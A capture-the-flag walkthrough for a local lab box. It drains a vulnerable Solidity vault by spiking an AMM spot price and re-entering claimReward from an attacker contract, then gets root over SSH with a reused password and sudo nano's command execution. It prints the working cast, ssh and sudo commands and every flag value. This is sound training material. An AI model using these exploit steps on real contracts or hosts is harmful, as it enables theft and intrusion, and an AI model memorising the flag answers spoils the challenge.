# Live Walkthrough (verified 2027-01-01)

This is a real, as-performed walkthrough of every flag in this box,
written after actually building the Docker image via
`docker build -t ctf-boxes/ledgerfall-god-vaultdrain:latest -f docker/Dockerfile .`,
running it with a test `CTF_SECRET`, and solving each flag against
that live container. No flag below was read off disk as a shortcut --
each was obtained via the technique described.

## Before you start

Build and run the box per the main [README](README.md#running-it).
`GET /` on port `8547` gives you `GovToken`, `GodAMM`, and `GodVault`'s
addresses, full Solidity source for all three, and ten pre-funded dev
accounts (private keys included) -- use any of `[1]`-`[9]` as your own
wallet. `GodAMM` starts seeded with 10 ETH / 500,000 GovToken, and
`GodVault` starts funded with 30 ETH. This box is the capstone: it
combines Case 6's manipulable-spot-price bug and Case 3's
pay-before-bookkeeping reentrancy bug in one function, `claimReward`.

## Flags 1 & 2 -- recon + source-read freebies

```
$ curl http://<host>:8547/
== Ledgerfall Labs -- Case 8: GodVault ==
...
$ curl http://<host>:8547/flags
{"1":"HLC{6d4bf2ec5f}","2":"HLC{dc21241be9}", "3":"locked -- ...", ...}
```

## Flags 3, 4 & 5 -- spike the price, then reenter the claim

`GodVault.claimReward` sizes your payout from `GodAMM.getPrice()` --
the same unprotected constant-product spot price as Case 6 -- *and*
sends that payout via a raw `call{value: reward}("")` before it
updates `claimedTotal[msg.sender]`, exactly like Case 3's vault. A
single swap both spikes the price and gives you GovToken to value
your "entitlement" against; an attacker contract's `receive()` then
re-enters `claimReward()` on every payout, each hop seeing the same
stale `claimedTotal` and collecting the same `reward` again, until the
vault's real ETH is gone.

```
$ cast send --rpc-url http://<host>:8545 \
    --private-key 0x59c6995e998f97a5a0044966f0945389dc9e86dae88c7a8412f4603b6b78690d \
    <GodAMM address> "swapETHForToken()" --value 0.01ether
```

That alone satisfies flag 3 (a player manipulated the price). For
flags 4 and 5, deploy a small attacker contract whose `receive()`
recursively calls `vault.claimReward()` (wrapped in `try/catch` so the
one hop that would exceed the vault's remaining balance just stops the
recursion instead of unwinding every prior successful payout in the
same transaction), mint it just enough GovToken to size each
`claimReward()` call at roughly 1/60th of the vault's current balance,
then fire it with an explicit, generous gas limit (cast's default gas
estimation under-counts deep reentrant recursion -- EIP-150's 63/64
rule shrinks the forwarded stipend every level deeper, so estimation
finds a smaller "successful" gas value and stops after far fewer hops
than intended):

```
$ cast call --rpc-url http://<host>:8545 <GodAMM address> "getPrice()(uint256)"
20040040040040040040040040040040
$ cast balance --rpc-url http://<host>:8545 <GodVault address>
30000000000000000000

# deploy Attacker(vault, 59), mint it ~2,495,004 GovToken sized against
# the post-swap price to pay ~0.5 ETH per hop, then:
$ cast send --rpc-url http://<host>:8545 \
    --private-key 0x59c6995e998f97a5a0044966f0945389dc9e86dae88c7a8412f4603b6b78690d \
    <attacker address> "attack()" --gas-limit 20000000

$ cast balance --rpc-url http://<host>:8545 <GodVault address>
11963963964000

$ curl http://<host>:8547/flags
{"1":"HLC{6d4bf2ec5f}","2":"HLC{dc21241be9}","3":"HLC{4c6bb335c3}",
 "4":"HLC{6a6ac0b966}","5":"HLC{33bc30e441}"}
```

The vault lands around 0.000012 ETH, comfortably under the 0.001 ETH
dust threshold `isSolved()` checks for.

## Flag 6 -- SSH foothold

```
$ ssh svc_godvault@<host> -p 22
(password: Capstone-Drain-1!  -- the deploy account's own password,
 reused here per entrypoint.sh's in-universe lesson about reuse)
$ cat ~/user.txt
HLC{4d13237f40}
```

## Flag 7 -- notes.txt

```
$ cat ~/notes.txt
To-do:
- Stop reusing the GodVault deploy account's password for this shell
  account's own login.
- Ops gave me passwordless sudo on 'nano' ages ago so I could patch
  config snippets without bugging IT for root. Never got around to
  asking for anything narrower.

Flag 7: HLC{22f88319e4}
```

## Flags 8-10 -- GTFOBins privesc via `nano`

`sudo -l` confirms the clue: passwordless `sudo` on `/usr/bin/nano`.
Nano 7.2's "Execute Command" feature (`Ctrl+T`) runs an arbitrary
command as root and inserts its stdout straight into the buffer --
a textbook GTFOBins entry for reading any file root can see:

```
$ sudo nano
<Ctrl+T> cat /var/log/ledgerfall_ops.log <Enter>
```
```
[ops] GodVault flagged for the independent audit the moment Wren's
engagement started -- combines two bug classes already found
elsewhere in this audit, in a single function this time
[ops] svc_godvault password unchanged since provisioning

Flag 8: HLC{c988eaed50}
```
```
$ sudo nano
<Ctrl+T> cat /root/audit_notes.txt <Enter>
```
```
This is the last contract in the engagement. Nobody got to it before
you did.

Flag 9: HLC{3af88c7ae0}
```
```
$ sudo nano
<Ctrl+T> cat /root/root.txt <Enter>
```
```
HLC{1d3a110a15}
```

All 10 flags obtained, end to end: spiking `GodAMM`'s spot price and
letting an attacker contract reenter `claimReward()` drains
`GodVault`'s real ETH (flags 1-5), then the SSH foothold and a
`sudo nano` GTFOBins privesc (its Execute Command feature, `Ctrl+T`)
gets you root (flags 6-10).
